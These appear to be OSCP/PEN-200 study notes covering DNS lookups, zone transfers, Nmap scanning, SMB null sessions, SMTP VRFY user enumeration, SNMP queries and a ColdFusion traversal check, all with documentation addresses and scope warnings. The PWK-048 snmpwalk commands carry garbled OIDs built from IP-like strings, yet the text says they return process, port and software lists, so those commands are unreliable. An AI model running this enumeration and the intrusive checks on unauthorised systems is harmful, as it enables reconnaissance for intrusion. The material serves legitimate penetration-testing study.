**Search tags:** #oscp/clip/pwk-027 #oscp/bok/information-gathering/active #oscp/reverse-dns-lookup [Summary commands](027%20-%20Reverse%20DNS%20Lookup%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The source sweeps only 20 addresses. This normalized loop removes the course's organization-name filter so that unrelated PTR names are not silently discarded; use only a bounded in-scope range.

### Query the course-sized range (documentation network)

```bash
for last in $(seq 72 91); do
  host "192.0.2.$last"
done
```

Replace `192.0.2` and the range with confirmed in-scope addresses. `seq 72 91` generates 20 final octets; the quoted address is passed as one argument to `host`.

### Keep only PTR answer lines

```bash
for last in $(seq 72 91); do
  host "192.0.2.$last" | awk '/domain name pointer/ { print $1, $5 }'
done
```

The filter prints the reverse-query name and PTR hostname for standard `host` output. Review unfiltered output if the format differs; do not filter only for one expected organization string.

### Check a PTR name forward

```bash
host www.example.com
```

Compare the resulting address with the original in-scope IP. A match supports the relationship but does not prove ownership or a live service.


<a id="pwk-028"></a>
### PWK-028 — Zone Transfers — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-028 #oscp/bok/information-gathering/active #oscp/zone-transfers [Summary commands](028%20-%20Zone%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The source directly demonstrates `host -t ns`, `host -l`, and a Bash loop. The script below is a safer, normalized equivalent: it accepts one domain, preserves full AXFR diagnostics, and avoids filtering away record types.

### Discover name servers

```bash
host -t ns example.com
```

### Test one server

```bash
host -l example.com ns1.example.com
```

`-l` requests a zone listing from the named server. Replace the domain and NS with values confirmed in scope.

### Test every advertised server (`axfr.sh`)

```bash
#!/usr/bin/env bash
set -u
domain=${1:?Usage: bash axfr.sh domain}
while IFS= read -r server; do
  printf '\n[*] AXFR %s via %s\n' "$domain" "$server"
  host -l "$domain" "$server"
done < <(host -t ns "$domain" | awk '/name server/ { print $NF }')
```

`awk` extracts the last field (the NS name) from standard `host -t ns` output. The process-substitution loop keeps each server as one value. Unlike the source's `grep "has address"`, this preserves both failed-transfer diagnostics and all returned record types.

Run only after confirming the domain is in scope:

```bash
bash axfr.sh example.com
```

The documentation domain is a placeholder; substitute the authorized assessment domain.


<a id="pwk-029"></a>
### PWK-029 — Port Scanning — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-029 #oscp/bok/information-gathering/active #oscp/port-scanning [Summary commands](029%20-%20Port%20Scanning%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

PWK 29 contains no runnable scan command; its transcript only defines port scanning and names Nmap/Masscan. These Nmap examples are supplemental staged recipes, use an authorized assigned target, and follow the current Exam Guide.

### Common TCP ports

```bash
mkdir -p scans
nmap -sT -n -T3 --top-ports 1000 --reason -oA scans/tcp-common 192.0.2.10
```

### Full TCP range when needed

```bash
nmap -sT -Pn -n -p- -T3 --reason -oA scans/tcp-all 192.0.2.10
```

### Service/version checks on discovered ports

```bash
nmap -sV --version-light -n -p 22,80,445 -T3 -oA scans/tcp-services 192.0.2.10
```

### Focused UDP check

```bash
nmap -sU -n -p 53,161 -sV --reason -oA scans/udp-focused 192.0.2.10
```

Replace `192.0.2.10` and port lists with authorized values. `-oA` stores normal, XML, and grepable output. Keep a separate basename per scan stage.


<a id="pwk-030"></a>
### PWK-030 — Connect Scan — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-030 #oscp/bok/information-gathering/active #oscp/connect-scan [Summary commands](030%20-%20Connect%20Scan%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The source uses Netcat to scan this range; Nmap `-sT` is a separate current exam-guide example. Both commands below are restricted to authorized targets.

### Netcat connect check — source lab method

```bash
nc -nvv -w 1 -z 192.0.2.10 3385-3395
```

Replace the documentation IP with the in-scope host. `-n` skips name lookups, `-vv` prints verbose status, `-w 1` sets a one-second wait, and `-z` checks ports without application data. Netcat is not named by the current Exam Guide; do not infer permission from the course demo.

### Nmap TCP connect scan — exam workflow

```bash
nmap -sT -n -p 3385-3395 -T3 --reason -oA scans/connect 192.0.2.10
```

`-sT` performs a full TCP connect, `-p` bounds the range, and `-oA` saves output. Replace the address/range with assigned values. Follow open ports with service detection.


<a id="pwk-031"></a>
### PWK-031 — SYN Scan — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-031 #oscp/bok/information-gathering/active #oscp/syn-scan [Summary commands](031%20-%20SYN%20Scan%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip explains SYN-scan behavior but shows no command. This supplemental Nmap syntax is documented and Nmap is named in OffSec's current Exam Guide.

### Bounded TCP SYN scan

```bash
nmap -sS -n -p 22,80,443 -T3 --reason -oA scans/syn-selected 192.0.2.10
```

Replace the documentation IP and ports with authorized values. `-sS` selects SYN scanning; `-n` avoids DNS; `-p` selects ports; `-T3` uses moderate timing; `--reason` explains reported states; `-oA` saves results. Use `sudo` when raw-packet privileges are required; otherwise choose `-sT`.


<a id="pwk-032"></a>
### PWK-032 — UDP Scan — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-032 #oscp/bok/information-gathering/active #oscp/udp-scan [Summary commands](032%20-%20UDP%20Scan%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The Netcat command reproduces the bounded lab probe. Use Nmap's documented UDP scan in exam work; silence must remain inconclusive.

### Netcat UDP probe — lab method

```bash
nc -unvv -w 1 -z 192.0.2.19 160-165
```

This is the lab's target/range; replace it only with explicitly authorized values. `-u` selects UDP, `-n` skips lookups, `-vv` shows verbose state, `-w 1` bounds waiting, and `-z` avoids application data. A silent response does not prove the port is open.

### Nmap UDP service check

```bash
nmap -sU -sV -n -p 161 --reason -oA scans/udp-161 192.0.2.10
```

Replace the documentation host/port with a scoped target. `-sV` adds protocol probes that may identify a silent service; retain `open|filtered` as unresolved when no response clarifies it.


<a id="pwk-033"></a>
### PWK-033 — Network Implication — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-033 #oscp/bok/information-gathering/active #oscp/network-implication [Summary commands](033%20-%20Network%20Implication%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip gives no scan command; it warns that an incorrect subnet assumption can send traffic through an overloaded uplink. These checks and the narrow scan are supplemental examples for an authorized assessment.

### Verify interface and route

```bash
ip -br address
ip route get 192.0.2.10
```

Replace the documentation target with an assigned host. Confirm the interface/prefix and the route's device, source address, and gateway before choosing any scan range.

### Narrow, slower scan

```bash
mkdir -p scans
nmap -sT -n -p 22,80,443 -T2 --reason -oA scans/low-impact 192.0.2.10
```

Replace host and ports with authorized values. `-T2` reduces probe pace; the narrow `-p` list limits traffic; `-oA` preserves evidence. Do not use a rate cap as a substitute for verifying scope and route.


<a id="pwk-034"></a>
### PWK-034 — Nmap — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-034 #oscp/bok/information-gathering/active #oscp/active-recon #oscp/nmap #oscp/port-scanning #oscp/service-enumeration [Summary commands](034%20-%20Nmap%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Replace `192.0.2.0/24` and `192.0.2.10` with authorized targets. Create the output folder once:

```bash
mkdir -p scans
```

**Host discovery**

```bash
nmap -sn -n -T3 -oA scans/hosts 192.0.2.0/24
```

**Common TCP ports; tune the count as needed**

```bash
nmap -sS -n --top-ports 1000 -T3 --reason -oA scans/common 192.0.2.10
nmap -sS -n --top-ports 100 -T3 --reason -oA scans/top100 192.0.2.10
```

**Selected TCP ports or all TCP ports**

```bash
nmap -sS -n -p 22,80,445 -T3 --reason -oA scans/selected 192.0.2.10
nmap -sS -Pn -n -p- -T3 --reason -oA scans/all-tcp 192.0.2.10
```

**Service/version detection on discovered ports**

```bash
nmap -sV --version-light -n -p 22,80,445 -T3 -oA scans/services-light 192.0.2.10
nmap -sV -n -p 22,80,445 -T3 -oA scans/services 192.0.2.10
```

**Focused UDP check when evidence warrants it**

```bash
nmap -sU -n -p 53,123,161 -sV -T3 --reason -oA scans/udp-focused 192.0.2.10
```

**Inspect an NSE script before using it**

```bash
nmap --script-help=smb-protocols
nmap -p 445 --script=smb-protocols -oA scans/smb-protocols 192.0.2.10
```

Run scripts only when the question is specific, the target is in scope, and the current exam rules permit the action.

<a id="pwk-035"></a>
### PWK-035 — Traffic Accountability — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-035 #oscp/bok/information-gathering/active #oscp/traffic-accountability [Summary commands](035%20-%20Traffic%20Accountability%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip runs a default Nmap scan against one lab host. These staged examples make the time/traffic trade-off explicit; all targets must be in scope.

### Common TCP baseline

```bash
nmap -sS -n --top-ports 1000 -T3 --reason -oA scans/tcp-common 192.0.2.10
```

The clip's measured 46 KB and about 9.5 seconds are lab-specific. `-oA` saves results; `-T3` uses moderate timing.

### Full TCP coverage when justified

```bash
nmap -sS -Pn -n -p- -T3 --reason -oA scans/tcp-all 192.0.2.10
```

Replace the documentation IP with the authorized host. `-p-` scans ports 1–65535; expect additional time and traffic. `-Pn` is for a known in-scope host when discovery probes are unnecessary or filtered.


<a id="pwk-036"></a>
### PWK-036 — Network Sweeping — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-036 #oscp/bok/information-gathering/active #oscp/network-sweeping [Summary commands](036%20-%20Network%20Sweeping%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip demonstrates Nmap host discovery, grepable output, a TCP/80 sweep, and a top-20 TCP sweep. These examples use documentation ranges; replace them only with authorized scope.

### Host discovery

```bash
nmap -sn -n -T3 -oA scans/host-sweep 192.0.2.0/24
awk '/Status: Up/ { print $2 }' scans/host-sweep.gnmap
```

`-sn` discovers hosts without port scanning. `-oA` saves normal, XML, and legacy grepable output; `awk` prints hosts marked up. Silence is not proof of absence.

### TCP/80 sweep

```bash
nmap -sT -n -p 80 -T3 --reason -oA scans/web-sweep 192.0.2.0/24
```

### Top 20 TCP ports

```bash
nmap -sT -n --top-ports 20 -T3 --reason -oA scans/top20 192.0.2.0/24
```

Review open ports, then use the staged per-host workflow in PWK 29 for interesting systems. Replace the documentation range with assigned scope.


<a id="pwk-037"></a>
### PWK-037 — OS Discovery — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-037 #oscp/bok/information-gathering/active #oscp/os-discovery [Summary commands](037%20-%20OS%20Discovery%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip compares broad `-A` output with service/OS probes. These staged commands narrow checks to discovered ports; replace example values with in-scope findings.

### Service/version detection

```bash
nmap -sV --version-light -n -p 21,53,445 -T3 --reason -oA scans/services 192.0.2.10
```

`-sV` probes services; `--version-light` reduces probe intensity; `-p` limits the check to discovered ports. A banner/version is a lead to verify.

### OS fingerprint

```bash
nmap -O -n -p 21,53,445 -T3 -oA scans/os-fingerprint 192.0.2.10
```

`-O` estimates the OS from packet responses and may be inconclusive. The lab example did not identify the exact OS through fingerprinting.

### Broad profile only when justified

```bash
sudo nmap -A -n -p 21,53,445 -T3 -oA scans/aggressive 192.0.2.10
```

`-A` combines OS detection, version detection, default scripts, and traceroute. It took about 90 seconds/~100 KB in the source lab; measure your own impact and prefer narrower probes where possible.


<a id="pwk-038"></a>
### PWK-038 — NSE Scripts — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-038 #oscp/bok/information-gathering/active #oscp/nse-scripts [Summary commands](038%20-%20NSE%20Scripts%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip describes NSE categories and inspecting script comments but shows no executable command. Nmap documents these supplemental help and single-script examples; the chosen target must be in scope.

### Inspect a script without running it

```bash
nmap --script-help=smb-protocols
```

### Run one targeted enumeration script

```bash
nmap -p 445 --script=smb-protocols -n --reason -oA scans/smb-protocols 192.0.2.10
```

Replace the documentation IP with an authorized host. `-p 445` limits the target port, `--script` selects only this script, `-n` skips DNS, `--reason` explains port state, and `-oA` saves output. Review the script's behavior and output before drawing conclusions.


<a id="pwk-039"></a>
### PWK-039 — SMB Enumeration — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-039 #oscp/bok/information-gathering/active #oscp/smb-enumeration [Summary commands](039%20-%20SMB%20Enumeration%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip scans a bounded lab range for TCP/139 and TCP/445, then uses `nbtscan` to map NetBIOS names. These commands use documentation addresses; substitute only assigned scope.

### Find SMB/NetBIOS TCP listeners

```bash
nmap -n -p 139,445 --open -T3 --reason -oA scans/smb-hosts 192.0.2.0/24
```

`-p` selects TCP ports 139 and 445, `--open` filters output to open ports, `-T3` uses moderate timing, and `-oA` saves results. Replace the documentation range with an authorized one.

### NetBIOS name sweep (legacy environments)

```bash
nbtscan 192.0.2.0/24
```

Use only on an authorized range. It may return host names and user hints; modern SMB systems may not respond to NetBIOS queries.


<a id="pwk-040"></a>
### PWK-040 — Null Sessions — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-040 #oscp/bok/information-gathering/active #oscp/null-sessions [Summary commands](040%20-%20Null%20Sessions%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Use only on an authorized host with SMB/RPC in scope. The connection and queries match the course workflow; the example IP is reserved documentation space.

### Connect with an empty username and no password

```bash
rpcclient -U "" -N 192.0.2.10
```

If the interactive prompt appears instead, submit an empty password only when authorized.

### Queries inside the `rpcclient` prompt

```bash
srvinfo
enumdomusers
getdompwinfo
```

`srvinfo` requests server details; `enumdomusers` requests account names; `getdompwinfo` requests domain password policy. Each query may be denied independently.


<a id="pwk-041"></a>
### PWK-041 — Enum4Linux — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-041 #oscp/bok/information-gathering/active #oscp/enum4linux [Summary commands](041%20-%20Enum4Linux%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The source command is `enum4linux -v`; its verbose trace helps identify the direct SMB/RPC query to repeat or troubleshoot. Substitute an in-scope IP for the documentation address.

```bash
enum4linux -v 192.0.2.10
```

Use focused options when you need one result rather than the broad default. Classic `enum4linux` syntax differs from `enum4linux-ng`; check `enum4linux -h` and confirm tool permissions for the assessment.

```bash
enum4linux -S 192.0.2.10
enum4linux -U 192.0.2.10
enum4linux -P 192.0.2.10
```

`-S` queries shares, `-U` queries users, and `-P` queries password policy. An empty or denied response is not proof that the data does not exist; verify important results with direct SMB/RPC queries.


<a id="pwk-042"></a>
### PWK-042 — SMB NSE Scripts — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-042 #oscp/bok/information-gathering/active #oscp/smb-nse-scripts [Summary commands](042%20-%20SMB%20NSE%20Scripts%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The source demonstrates `smb-enum-users`; this copy adds output capture and avoids an unnecessary scan of both SMB ports. Replace the documentation IP and port with the authorized host and observed open port. Confirm tool permissions for the assessment.

```bash
nmap -n -p 445 --script smb-enum-users -oN scans/smb-users.txt 192.0.2.10
```

The video also runs this legacy command against a lab host:

```bash
nmap -p 139,445 --script=smb-check-vulns --script-args=unsafe=1 192.0.2.10
```

This is **legacy lab-only syntax**: `smb-check-vulns` is not a current script to rely on, and `unsafe=1` enables intrusive checks. Do not run it against real systems. Check the installed script list with `nmap --script-help 'smb-*'`, then read the specific script documentation before selecting a supported, narrowly scoped check.


<a id="pwk-043"></a>
### PWK-043 — SMTP Enumeration — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-043 #oscp/bok/information-gathering/active #oscp/smtp-enumeration [Summary commands](043%20-%20SMTP%20Enumeration%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Connect interactively as in the clip, substituting the assigned in-scope host for the documentation address:

```bash
nc -nv 192.0.2.20 25
```

Enter these SMTP protocol commands one at a time at the Netcat prompt:

```text
VRFY bob
VRFY idontexist
QUIT
```

The lab returned `250` and `550` respectively; those responses are not universal guarantees. `nc` is not named in the Exam Guide, so check the current assessment tool rules before relying on it.


<a id="pwk-044"></a>
### PWK-044 — VRFY Script — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-044 #oscp/bok/information-gathering/active #oscp/vrfy-script [Summary commands](044%20-%20VRFY%20Script%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

This reproduces the lesson’s `VRFY`-then-filter workflow with a per-connection timeout. Replace the documentation-range IP with the authorized SMTP host, and populate `users.txt` only with engagement-derived candidates. Confirm automation is allowed before running it.

```bash
while IFS= read -r user; do
  response=$(printf 'VRFY %s\r\n' "$user" | nc -n -w 2 192.0.2.20 25 2>/dev/null)
  printf '%s\n' "$response" | grep '^250 ' && printf 'Candidate: %s\n' "$user"
done < users.txt
```

`printf` supplies the SMTP `VRFY` line ending; `nc -n -w 2` skips DNS and bounds the connection; `grep '^250 '` selects positive-code replies. This is SMTP account enumeration, so run only on an authorized target and within the stated assessment rules.


<a id="pwk-045"></a>
### PWK-045 — Python Port — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-045 #oscp/bok/information-gathering/active #oscp/python-port [Summary commands](045%20-%20Python%20Port%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Run the lesson’s Python 2 client for one candidate at a time after setting its `TARGET` value to the authorized lab host:

```bash
python2 vrfy.py bob
python2 vrfy.py idontexist
```

These commands use the two example inputs from the clip. The target is hard-coded in the source script; update it to an authorized host first. The client is a historical learning example, not a current exam requirement; do not use the suggested file-driven extension without confirming scope and assessment rules.


<a id="pwk-046"></a>
### PWK-046 — SNMP Enumeration — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-046 #oscp/bok/information-gathering/active #oscp/snmp-enumeration [Summary commands](046%20-%20SNMP%20Enumeration%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

This clip is conceptual and shows no command. The following is a supplemental, narrowly scoped UDP/161 check that applies its enumeration context; continue to [[47 - SNMP MiB|PWK 47]] for SNMP-aware community and MIB queries.

```bash
sudo nmap -n -sU -sV -p 161 -oN scans/snmp-161.txt 192.0.2.30
```

Replace `192.0.2.30` with the authorized host. Interpret `open|filtered` as ambiguous and verify with an SNMP-aware request. Nmap is named by the current Exam Guide; use only authorized targets and assessment-permitted options.


<a id="pwk-047"></a>
### PWK-047 — SNMP MiB — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-047 #oscp/bok/information-gathering/active #oscp/snmp-mib [Summary commands](047%20-%20SNMP%20MiB%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Start with the source’s bounded UDP scan. Replace the documentation IP with a single authorized target; retain `open|filtered` as an uncertain result.

```bash
sudo nmap -n -sU --open -p 161 -oN scans/snmp-161.txt 192.0.2.30
```

The clip uses a community-string list and IP list with `onesixtyone`. This is a bounded course-lab example; the tool is not named in the Exam Guide. Keep the files to authorized input only:

```bash
printf 'public\n' > community.txt
printf '192.0.2.30\n' > targets.txt
onesixtyone -c community.txt -i targets.txt
```

Use `public` only if it is an explicitly authorized lab candidate; do not treat it as a default credential to try broadly. For actual MIB queries, continue to [PWK 48 — SNMPWalk](048%20-%20SNMPWalk%20—%20OSCP%20Study%20Summary.md).


<a id="pwk-048"></a>
### PWK-048 — SNMPWalk — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-048 #oscp/bok/information-gathering/active #oscp/snmpwalk [Summary commands](048%20-%20SNMPWalk%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support for host/service discovery and DNS, SMB, SMTP, and SNMP enumeration.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The clip uses SNMPv1 with the lab’s `public` read community. These focused queries are more useful than dumping the full tree. Change the community and IP to authorized values only.

```bash
snmpwalk -v1 -c public 192.0.2.30 192.0.2.1.192.0.2.3.2.1.2
snmpwalk -v1 -c public 192.0.2.30 192.0.2.1.192.0.2.2.1.3
snmpwalk -v1 -c public 192.0.2.30 192.0.2.1.192.0.2.4.3.1.2
```

The OIDs request process names, TCP local ports, and installed software respectively. Use only a known/authorized community; `public` is the course-lab value, not a general credential guess. See [PWK 47 — SNMP MIB](047%20-%20SNMP%20MiB%20—%20OSCP%20Study%20Summary.md) for the OID meanings.


<a id="pwk-133"></a>
### PWK-133 — Simulated Pentest — Scope and Initial Reconnaissance

**Search tags:** #oscp/clip/pwk-133 #oscp/bok/information-gathering/active #oscp/simulated-pentest [Summary commands](133%20-%20Simulated%20Pentest%20%E2%80%94%20Scope%20and%20Initial%20Reconnaissance.md#commands) · Detailed lesson

**BOK alignment:** Partial integrated scope and reconnaissance context.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

The lab's hostnames and addresses are fictitious. On an authorized lab host, a focused check for the lesson's web port could be:

```bash
nmap -n -Pn -sT -sV -p 81 -oN scans/admin-web-81.txt 192.0.2.10
curl -i http://192.0.2.10:81/
```

`192.0.2.10` is a documentation address; replace it only with an in-scope lab host. Nmap records the port/service response; `curl -i` records HTTP status and headers. An empty body alone does not establish a vulnerability.


## Vulnerability Scanning

**Exam area:** `#oscp/bok/vulnerability-scanning`. Partial support. PWK-051 covers OpenVAS, which the current Exam Guide prohibits as a mass vulnerability scanner.

<a id="pwk-049"></a>
### PWK-049 — Vulnerability Scanning — Focused Checks and Risk

**Search tags:** #oscp/clip/pwk-049 #oscp/bok/vulnerability-scanning #oscp/vulnerability-scanning [Summary commands](049%20-%20Vulnerability%20Scanning%20%E2%80%94%20Focused%20Checks%20and%20Risk.md#commands) · Detailed lesson

**BOK alignment:** Partial support. PWK-051 covers OpenVAS, which the current Exam Guide prohibits as a mass vulnerability scanner.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

This clip teaches scan selection, not a particular scanner command. Do not copy an indiscriminate scan such as `nmap --script all <host>`: the video explicitly warns it can be intense, unoptimized, and take over an hour. For a concrete, evidence-led NSE example, continue to [PWK 50 — More NSE Scripts](050%20-%20More%20NSE%20Scripts%20—%20OSCP%20Study%20Summary.md) and inspect that script’s current documentation before use.


<a id="pwk-050"></a>
### PWK-050 — More NSE Scripts — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-050 #oscp/bok/vulnerability-scanning #oscp/more-nse-scripts [Summary commands](050%20-%20More%20NSE%20Scripts%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support. PWK-051 covers OpenVAS, which the current Exam Guide prohibits as a mass vulnerability scanner.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Inspect the intrusive script before use:

```bash
nmap --script-help http-vuln-cve2010-2861
```

The source’s focused ColdFusion check is retained only as an isolated lab example. It actively tests a traversal and can retrieve sensitive administrator material; replace the documentation IP with a deliberately vulnerable lab host.

```bash
nmap -n -p 80 --script http-vuln-cve2010-2861 -oN scans/coldfusion-check.txt 192.0.2.40
```

Do not run the script against systems outside explicit authorization. The source’s broad `--script all` scan is intentionally omitted as an executable recipe; the lesson warns that it is intense, unoptimized, and potentially very slow.


<a id="pwk-051"></a>
### PWK-051 — OpenVAS — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-051 #oscp/bok/vulnerability-scanning #oscp/openvas [Summary commands](051%20-%20OpenVAS%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Partial support. PWK-051 covers OpenVAS, which the current Exam Guide prohibits as a mass vulnerability scanner.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Exam rule: do not run these commands during the OSCP exam.** The names below are the 2013 Kali lab commands shown in the video; they are historical and may not exist on current Kali. OpenVAS/Greenbone mass scanning is prohibited by the current Exam Guide.

```bash
openvas-setup
openvas-start
```

The video’s local management interface was `https://127.0.0.1:9392`. For allowed exam enumeration, use service-specific checks and manually validate any candidate finding.


## Fixing Exploits and Memory Corruption

**Exam area:** `#oscp/bok/fixing-exploits`. Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

<a id="pwk-052"></a>
### PWK-052 — Buffer Overflows — Stack Memory and Input Corruption

**Search tags:** #oscp/clip/pwk-052 #oscp/bok/fixing-exploits #oscp/buffer-overflow [Summary commands](052%20-%20Buffer%20Overflows%20%E2%80%94%20Stack%20Memory%20and%20Input%20Corruption.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

This clip explains stack behavior but shows no program, target input, debugger state, or command to reproduce. Use the exact lab program and debugger workflow in [PWK 53 — Vulnerable Code](053%20-%20Vulnerable%20Code%20—%20OSCP%20Study%20Summary.md) rather than inventing an input here.


<a id="pwk-053"></a>
### PWK-053 — Vulnerable Code — OSCP Study Summary

**Search tags:** #oscp/clip/pwk-053 #oscp/bok/fixing-exploits #oscp/vulnerable-code [Summary commands](053%20-%20Vulnerable%20Code%20%E2%80%94%20OSCP%20Study%20Summary.md#commands) · Detailed lesson

**BOK alignment:** Supporting lab depth for high-level buffer-overflow theory; debugger, offset, and payload values are course-build specific.

**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

This lesson demonstrates a Windows lab executable and OllyDbg GUI, not a copyable shell command. The useful actions are **F2** (set breakpoint) and **F7** (step into); use them only with the isolated course binary. The demonstrated input comparison is 10 `A`s versus 80 `A`s.


<a id="pwk-054"></a>
